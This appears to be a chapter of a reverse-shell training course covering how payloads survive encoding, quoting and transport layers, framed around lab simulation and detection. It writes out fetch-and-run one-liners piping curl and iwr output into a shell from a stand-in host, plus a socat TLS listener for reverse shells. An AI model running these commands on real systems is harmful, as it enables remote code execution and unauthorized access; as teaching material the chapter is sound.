# Encoding, quoting and transport

A payload is parsed by several layers before it executes. Each layer can consume a quote, split a word, interpret a variable or reject a character. Encoding is how you move bytes through those layers; quoting is how you make the final interpreter see the command you intended.

> All examples are simulated and use documentation addresses. Encoding is not a security control and does not make unauthorized testing acceptable.

## Two different problems

| Problem | Tool |
|---|---|
| The transport mangles characters | Encoding (URL, base64, JSON escaping) |
| The final shell misparses the command | Quoting and syntax for that shell |
| The target expects a specific encoding | Match the target (for example PowerShell UTF-16LE) |
| The payload is too long for one field | Chunking or a fetch-and-run stage |

Encoding a syntactically invalid command does not make it valid. It only changes the bytes on the wire.

## Shell quoting layers

Consider a command that must pass through a web form, a JSON parser, a web framework and `/bin/sh`:

```text
browser form -> JSON -> framework -> shell -> command
```

Each layer has rules:

| Layer | Special characters |
|---|---|
| URL | `%`, `&`, `=`, `+`, space |
| JSON | `"`, `\`, control characters |
| HTML | `<`, `>`, `&`, quotes |
| POSIX shell | space, `'`, `"`, `$`, `` ` ``, `\`, `;`, pipe, `&`, newline |
| PowerShell | quotes, `$`, backtick, `;`, pipe, braces |
| cmd.exe | `%`, `&`, pipe, `<`, `>`, `^` |

A single quote that survives JSON may be consumed by the shell. A space that survives the shell may be split by the framework.

## Base64

Base64 maps arbitrary bytes to a text alphabet (RFC 4648). It is reversible by anyone; it is not encryption.

Linux:

```bash
printf %s 'id; uname -a' | base64 -w0
# aWQ7IHVuYW1lIC1h
```

Decode:

```bash
echo aWQ7IHVuYW1lIC1h | base64 -d
```

PowerShell:

```powershell
[Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes('id'))
[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('aWQ='))
```

Base64 is useful when the transport mangles quotes or newlines. It is not useful as “evasion”: the encoded string is visible in command lines, and the decoder is a detectable process.

## PowerShell `-EncodedCommand`

PowerShell expects **UTF-16LE** bytes encoded as base64:

```bash
printf %s 'Write-Output "hello"' | iconv -f UTF-8 -t UTF-16LE | base64 -w0
```

Then:

```powershell
powershell -NoProfile -NonInteractive -EncodedCommand <base64>
```

A UTF-8 base64 string is a different byte sequence and usually fails. This is a common lab error.

`-EncodedCommand` does not hide the command from process telemetry. The command line contains the encoded string, and EDR can decode it.

## URL encoding

URL encoding protects characters that a web parser would interpret:

```text
space -> %20
;     -> %3B
&     -> %26
%     -> %25
```

Double encoding is sometimes needed when a framework decodes once before the payload reaches the shell:

```text
;  -> %3B -> %253B
```

Count the decoders. A payload encoded once and decoded twice will not match.

## JSON escaping

JSON strings require escaping for `"`, `\` and control characters. A shell command inside a JSON string must survive both:

```json
{"note":"id; uname -a"}
```

If the command contains a double quote, it must be escaped for JSON and then for the shell. This is where a payload that works in a terminal fails in an API request.

## HTML entities

If the input is rendered into HTML before being processed, entities such as `&amp;`, `&lt;` and `&#x3b;` may be decoded. HTML entity encoding is not a shell quoting mechanism; it is a parser layer. Do not assume it protects anything.

## Fetch-and-run

Instead of embedding the whole payload, a small command can fetch a larger stage:

```text
curl -fsSL https://stage.example.com/lab.sh | sh
```

or PowerShell:

```text
iwr https://stage.example.com/lab.ps1 -UseBasicParsing | iex
```

Implications:

- a second network destination and a second detection point;
- TLS certificate validation matters;
- the fetched content may change between runs;
- a blocked stage URL breaks the chain;
- the target needs the client (`curl`, `wget`, `iwr`).

A fetch-and-run payload is a delivery mechanism, not a shell. It still needs a listener and a compatible payload.

## TLS-wrapped transport

A TLS listener protects the session in transit:

```text
socat OPENSSL-LISTEN:4443,cert=lab.crt,key=lab.key,verify=0 -
```

- `verify=0` encrypts but does not authenticate the peer.
- The payload must speak TLS.
- Certificate verification requires a trust anchor on the target.
- TLS does not hide the destination IP and port from flow logs.

A TLS reverse shell is still a reverse shell. It can be detected by process behavior and flow metadata even when the payload is encrypted.

## HTTP, DNS and other transports

A bidirectional byte stream can be carried over:

| Transport | Characteristics |
|---|---|
| HTTP polling | Works through proxies; higher latency |
| WebSocket | Full duplex; may be allowed by the proxy |
| DNS | Often allowed; slow, noisy, unreliable |
| ICMP | Often blocked; poor for interactive use |
| SSH | Authenticated and encrypted; requires credentials |

The detection model changes with the transport, but the authorization question does not: was the access permitted, scoped and logged?

## Encoding is not evasion

Encoding can:

- preserve bytes through a parser;
- satisfy a target API;
- avoid a literal string match;
- make a command line harder to read for a human.

Encoding cannot:

- make an unauthorized action authorized;
- guarantee bypass of EDR or network controls;
- hide process ancestry, file writes or network flows;
- replace authentication or encryption.

Modern defenders use behavior, memory, reputation and correlation. A base64 string is not invisible.

## Lab checklist

1. Identify the final interpreter.
2. Identify every parser between input and interpreter.
3. Encode only for the transport.
4. Quote for the final interpreter.
5. Verify the exact bytes on the target.
6. Record the encoded and decoded forms.
7. Check that the command line and process tree are visible to telemetry.

## Simulate it

- [Encoding — quoting layers, base64 and PowerShell](#/sim/revshell-encoding)
- [Payload families](#/sim/revshell-listener)

## References and further reading

- [RFC 4648 — Base16, Base32 and Base64](https://www.rfc-editor.org/rfc/rfc4648)
- [RFC 3986 — URI Generic Syntax](https://www.rfc-editor.org/rfc/rfc3986)
- [JSON — RFC 8259](https://www.rfc-editor.org/rfc/rfc8259)
- [PowerShell — about_PowerShell_exe](https://learn.microsoft.com/powershell/module/microsoft.powershell.core/about/about_powershell_exe)
- [GNU Bash — quoting](https://www.gnu.org/software/bash/manual/html_node/Quoting.html)
- [Microsoft — cmd.exe quoting](https://learn.microsoft.com/windows-server/administration/windows-commands/cmd)
- [MITRE ATT&CK — T1027 Obfuscated Files or Information](https://attack.mitre.org/techniques/T1027/)
- [MITRE ATT&CK — T1059 Command and Scripting Interpreter](https://attack.mitre.org/techniques/T1059/)

Next: [Bind shells, NAT and the direction of trust](#/learn/revshell-06-bind-shells-nat).
